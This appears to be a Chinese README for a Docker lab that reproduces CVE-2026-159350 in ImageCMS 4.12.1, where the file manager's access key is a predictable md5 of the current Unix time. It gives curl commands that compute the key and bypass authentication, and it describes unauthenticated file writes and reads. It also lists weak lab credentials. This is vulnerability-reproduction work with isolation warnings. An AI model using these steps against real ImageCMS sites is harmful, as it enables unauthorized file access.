# ImageCMS 4.12.1 漏洞复现交付（CVE-2026-159350）

本目录是针对 **ImageCMS 4.12.1** 的复现环境 + 证据链。结论：**CVE-2026-159350 复现成功（PASS）** ——
内置 Responsive FileManager 的访问密钥是 `md5(time())`（服务器当前 Unix 秒的 MD5，可预测），
匿名攻击者按服务器 `Date` 头枚举 ±4 秒即可通过 `application/third_party/filemanager/dialog.php`
的 akey 检查，拿到 RF 会话后经 `execute.php?action=create_file` 往 `/uploads/` 写入 HTML（由站点源
提供），并经 `ajax_calls.php?action=get_file` 读取 `/uploads/` 之外的 docroot 文件。详见
`REPORT-CVE-2026-159350.md`。

## 目录

| 路径 | 说明 |
|---|---|
| `MANIFEST.json` | 交付契约（镜像 digest、瘦身审计、外部 tar 哈希、CVE 结论/证据字段） |
| `REPORT-CVE-2026-159350.md` | 详细复现报告（前置条件、环境、步骤、判定依据、对照、边界） |
| `poc/cve-2026-159350.py` | 独立 PoC（8 项检查含 3 项对照；末行 `REPRO_VERDICT: PASS ...`） |
| `evidence/CVE-2026-159350.pcap` | 144 帧真实抓包（含本次 nonce `RV-425aa615bc03b186beda9a75` 与全部触发请求） |
| `evidence/SHA256SUMS`、`evidence/MAP.tsv` | 证据校验和 / 抓包溯源 |
| `docs/CVE-2026-159350-nvd-candidates.md` | NVD / CVE.org 关键词扩展候选文档（本轮 0 条入选） |
| `README.md` | 本文件（索引导航 + 环境使用说明） |

镜像 tar 不在本交付目录内：由交付人放在外部目录（本机为 `/home/wsl/chat/docker_tar/`，文件名
`imagecms_4.12.1.tar`；校验和以 `MANIFEST.json` 的 `tar_sha256` / `tar_bytes` 为准，不依赖
`.tar.sha256` 伴生文件）。

## 镜像

- 镜像 tag：`imagecms:4.12.1`；镜像 digest：
  `sha256:77e9d72543fcfd2037a301a8ee3c48fd1722f414c4e88c0b68b8a181acb51ba9`
  （`docker image inspect imagecms:4.12.1 --format '{{.Id}}'`）。
- 导入与校验（在存放 tar 的外部目录里执行）：

  ```bash
  sha256sum *.tar        # 与 MANIFEST.json 的 image.tar_sha256 比对
  stat -c%s *.tar        # 与 MANIFEST.json 的 image.tar_bytes 比对
  docker load -i <校验通过的那个 tar 文件>
  docker images          # 导入后镜像名：imagecms:4.12.1
  ```

- 内容：`docker.1ms.run/library/php:7.4-apache`（Debian 11 bullseye）+ Apache 2.4 + PHP 7.4
  （mysqli / pdo_mysql / gettext）+ MariaDB 10.5（与 Web 同容器，数据库预置在镜像内）；
  **上游 ImageCMS `v4.12.1`（commit `deed4d6c6eb593eba03208c7debac9cd21302915`）源码原样**放在
  `/var/www/html`，composer 依赖（`application/third_party` 自动加载，composer 1.10.26）在构建期安装。
- 瘦身审计摘要（`image.slimming`，profile `repro-rebuild`）：
  - `before_bytes` = 1017560474（同 Dockerfile `--build-arg SLIM=0` 基线镜像）
  - `after_bytes` = 904670621（最终镜像，`docker image inspect --format '{{.Size}}'` 实测）
  - `methods`：multi-stage-vendor-build（app 阶段 composer install，`COPY --from`）、
    no-install-recommends、same-layer-apt-cleanup、drop-docs-man-locale、drop-tests-and-install-dumps、
    copy-chown-instead-of-chown-r（避免 chown -R 整树再复制一层）、innodb-log-8m

## 启动与访问

```bash
docker run -d --name icms-lab-40 -P imagecms:4.12.1
docker port icms-lab-40 80/tcp          # 例如 0.0.0.0:32903
curl -sS --noproxy '*' http://127.0.0.1:<端口>/            # 期望 HTTP 200，<title>ImageCMS Lab</title>
curl -sS --noproxy '*' http://127.0.0.1:<端口>/admin/login # 期望 HTTP 200，<title>Панель управления - Image CS</title>
docker rm -f icms-lab-40                # 验证后清理（容器内数据不持久，DB 在镜像层里）
```

- **`-P` 每次启动都会重新分配宿主端口**，请用 `docker port` 现查，不要写死端口。
- 容器启动即后台起 MariaDB（entrypoint 等 `mysqladmin ping` 就绪后再起 Apache），首次访问若返回 502/500
  可等几秒重试；`HEALTHCHECK` 每 30 秒探 `http://127.0.0.1/`。
- 默认凭据（本机实验用，弱口令）：
  - ImageCMS 后台（`/admin/login`）：用户 `Administrator`，密码 `ImageCmsAdmin2026!`
    （按上游 install 模块算法 `crypt(DX_Auth::_encode(pass))` 入库）
  - MariaDB（容器内 `localhost`）：库 `imagecms`，用户 `imagecms` / 密码 `imagecmslab`；
    `root` 无密码（仅容器内 socket）
  - 这些凭据不能通过环境变量覆盖（镜像里是预置文件），需要改请改 `application/config/database.php`。

## 一键验证（漏洞）

```bash
PORT=$(docker port icms-lab-40 80/tcp | head -1 | awk -F: '{print $NF}')

# 对照：无 akey -> Access Denied!
curl -sS --noproxy '*' "http://127.0.0.1:$PORT/application/third_party/filemanager/dialog.php?lang=en_EN"

# 触发：md5(当前秒) 作为 akey -> 返回 Responsive FileManager 页面并下发 PHPSESSID
K=$(printf %s "$(date +%s)" | md5sum | cut -d' ' -f1)
curl -sS --noproxy '*' -c /tmp/imcms.rf "http://127.0.0.1:$PORT/application/third_party/filemanager/dialog.php?lang=en_EN&akey=$K" | head -3

# 更完整的判定：直接跑 PoC（会把 nonce 带进请求；不抓包也能打印 8 项检查）
python3 poc/cve-2026-159350.py --target "http://127.0.0.1:$PORT"
```

## 已知现象（不是镜像坏了）

- 上游 ImageCMS 4.12.1 是 2017 年的代码（PHP 5.5 / MySQL 5.5 年代）。镜像里用 PHP 7.4 + MariaDB 10.5，
  并设 `sql_mode=''`（MariaDB 默认 `STRICT_TRANS_TABLES` 会让上游旧 INSERT 报错）；PHP 设置了
  `display_errors=Off`、`error_reporting` 去掉 deprecated/notice/warning。
- 站点标题是安装时写入 `settings_i18n` 的 `ImageCMS Lab`；`/` 页面语言是俄语（种子数据只有 ru/uk 两种语言）。
- `application/modules/install/install.php` 已按 installer 收尾步骤改名为 `_install.php`，
  `application/config/cms.php` 的 `is_installed` 保持上游的 `TRUE`。
- `.htaccess` 的 rewrite 白名单（`application/third_party/(tinymce|filemanager).*`）是本漏洞能直达
  filemanager 入口的前提，镜像里 Apache 设了 `AllowOverride All` + `mod_rewrite`，请勿关掉。
- filemanager 的 `config/config.php` 顶部有 `session_start()`，因此 `dialog.php` 的 `Set-Cookie: PHPSESSID`
  是正常现象；`execute.php` 无会话时返回 200 + body `forbiden`（上游 Response 类不强设状态码），
  有会话才写文件。
- 抓包状态在 `~/.cache/vuln-repro-capture/<tag>/`（不在交付目录、不在 `/tmp`）。

## 安全声明

- 镜像内是**弱默认口令**与**故意留出的未认证文件管理入口**；`docker run -P` 会把 80 端口发布到宿主
  所有接口（0.0.0.0）。**严禁把该容器暴露到公网或不可信网络**，只在隔离实验环境里使用。
- 容器不需要 `--privileged` / `--cap-add` / `--device` / docker.sock / 宿主网络；不要加。
- 验证完请 `docker rm -f icms-lab-40`；抓包留下的 `~/.cache/vuln-repro-capture/icms40-CVE-2026-159350/`
  如不再需要可 `capture-pcap.sh discard icms40-CVE-2026-159350`。

## 边界（这个环境不展示什么）

- 只验证了 CVE-2026-159350（bundled Responsive FileManager 可预测 akey → 未认证文件写入/读取）。
  没有测 ImageCMS 自身后台/login/其它模块，也没有测 filemanager 的 `upload.php`、ZIP 解压路径穿越
  （issue 里提到的延伸）、`delete_folder` 等其它 action。
- 环境是 PHP 7.4 + MariaDB 10.5 的复现版（非 2017 年 PHP 5.5 原样部署）；安装是脚本化的等价步骤，
  不是浏览器安装向导。
- 服务器时钟在本环境与宿主一致（PoC 命中 delta=0s）；跨时钟偏移场景 PoC 做了 ±4 秒候选枚举。
- 扩展检索（NVD + CVE.org，关键词 `imagecms`）本轮 0 条入选（见
  `docs/CVE-2026-159350-nvd-candidates.md`）：另 3 条同产品候选因 `other-product` / `version-mismatch`
  被跳过，没有做额外候选复现。

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-159350 | PASS | 144 | evidence/CVE-2026-159350.pcap | poc/cve-2026-159350.py | REPORT-CVE-2026-159350.md | unauthenticated akey=md5(1798256614)=6e7e8fef406efb65c76b59f3aad8bf49 accepted by dialog.php (RF session cookie, delta=0s vs Date header); created /uploads/cve-2026-159350-RV-425aa615bc03b186beda9a75.html via execute.php create_file (File successfully saved.), file served with text/html and the nonce payload; ajax_calls.php get_file read ../robots.txt (docroot, outside /uploads/); controls: no/wrong akey Access Denied, execute.php without session forbiden |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
